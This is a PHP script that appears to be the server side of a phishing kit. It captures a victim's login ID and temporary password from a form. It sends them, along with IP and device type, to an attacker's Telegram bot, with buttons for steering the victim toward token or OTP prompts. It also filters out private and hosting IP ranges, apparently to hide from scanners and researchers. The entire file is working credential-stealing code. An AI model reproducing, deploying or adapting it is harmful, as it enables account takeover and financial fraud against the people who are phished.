<?php
session_start();
include("settings.php");


function esIpSospechosa($ip) {
    $patronesSpam = [
        '/^10\./',           // TODAS las IPs que inician con 10.x.x.x (Redes privadas)
        '/^141\.98\.10\./',  // Patrón conocido de spam
        '/^185\.129\./',     // Otra red sospechosa
        '/^5\.188\./',       // Más patrones
        '/^91\.200\.12\./',  // Añade tus propios patrones
        '/^107\.189\./',     // IPs de hosting
        '/^45\.155\.205\./', // Spam conocido
        '/^192\.168\./',     // Red local
        '/^172\.(1[6-9]|2[0-9]|3[0-1])\./', // Otra red privada
    ];
    
    foreach ($patronesSpam as $patron) {
        if (preg_match($patron, $ip)) {
            return true;
        }
    }
    
    return false;
}


function bloquearIp($ip, $razon = "Patrón de IP sospechosa") {
    $ARCHIVO_IP_BLOQUEADAS = "ip_bloqueadas.json";
    
    $listaNegra = [];
    if (file_exists($ARCHIVO_IP_BLOQUEADAS)) {
        $listaNegra = json_decode(file_get_contents($ARCHIVO_IP_BLOQUEADAS), true) ?: [];
    }
    

    $listaNegra[$ip] = [
        'timestamp' => time(),
        'razon' => $razon,
        'patron' => $ip
    ];
    
    file_put_contents($ARCHIVO_IP_BLOQUEADAS, json_encode($listaNegra));
    

    $log = date('Y-m-d H:i:s') . " - IP $ip bloqueada: $razon\n";
    file_put_contents("bloqueos.log", $log, FILE_APPEND);
    

    global $token, $chat_id;
    
    $mensajeAlerta = "🚫 IP BLOQUEADA\n";
    $mensajeAlerta .= "IP: $ip\n";
    $mensajeAlerta .= "Razón: $razon\n";
    $mensajeAlerta .= "Fecha: " . date('Y-m-d H:i:s');
    
    @file_get_contents("https://api.telegram.org/bot$token/sendMessage?" . http_build_query([
        'chat_id' => $chat_id,
        'text' => $mensajeAlerta
    ]));
}


function verificarIp($ip) {
    // Verificar patrones de spam
    if (esIpSospechosa($ip)) {
        $patronEncontrado = "";
        
        // Determinar qué patrón coincidió
        $patrones = [
            '/^10\./' => "IP privada (10.x.x.x)",
            '/^141\.98\.10\./' => "Patrón spam conocido",
            '/^185\.129\./' => "Red sospechosa",
            '/^5\.188\./' => "IP de hosting",
            '/^91\.200\.12\./' => "Patrón específico",
            '/^107\.189\./' => "IP datacenter",
            '/^45\.155\.205\./' => "Spam conocido",
            '/^192\.168\./' => "IP privada (192.168.x.x)",
            '/^172\.(1[6-9]|2[0-9]|3[0-1])\./' => "IP privada (172.16-31.x.x)"
        ];
        
        foreach ($patrones as $patron => $descripcion) {
            if (preg_match($patron, $ip)) {
                $patronEncontrado = $descripcion;
                break;
            }
        }
        
        bloquearIp($ip, $patronEncontrado);
        header("Location: sleep.html");
    }
    
    return true;
}

// =REM
$ip = $_SERVER['REMOTE_ADDR'];

// REM1
verificarIp($ip);

if ($_SERVER["REQUEST_METHOD"] == "POST") {
    $pp1 = $_POST['pp1'] ?? '';
    $pp2 = $_POST['pp2'] ?? '';
    
    $_SESSION['usuario'] = $pp1;

    $userAgent = strtolower($_SERVER['HTTP_USER_AGENT']);
    $dispositivo = (preg_match('/android|iphone|ipad|mobile/i', $userAgent)) ? 'movil' : 'pc';
    $_SESSION['dispositivo'] = $dispositivo;

    $mensaje = "📥 AVANZ LOGIN\n";
    $mensaje .= "ID: $pp1\n";
    $mensaje .= "Clave temporal: $pp2\n";
    $mensaje .= "Modo: $dispositivo\n";
    $mensaje .= "Red: $ip";

    $botones = [
        [
            ["text" => "📩 TOKEN", "callback_data" => "TOKEN|$pp1"],
            ["text" => "❌ TOKEN ERROR", "callback_data" => "TOKEN-ERROR|$pp1"]
        ],
        [
            ["text" => "⚠️ LOGIN ERROR", "callback_data" => "LOGIN-ERROR|$pp1"]
        ]
    ];

    file_get_contents("https://api.telegram.org/bot$token/sendMessage?" . http_build_query([
        'chat_id' => $chat_id,
        'text' => $mensaje,
        'reply_markup' => json_encode(['inline_keyboard' => $botones])
    ]));

    header("Location: sleep.html");
    exit();
}
?>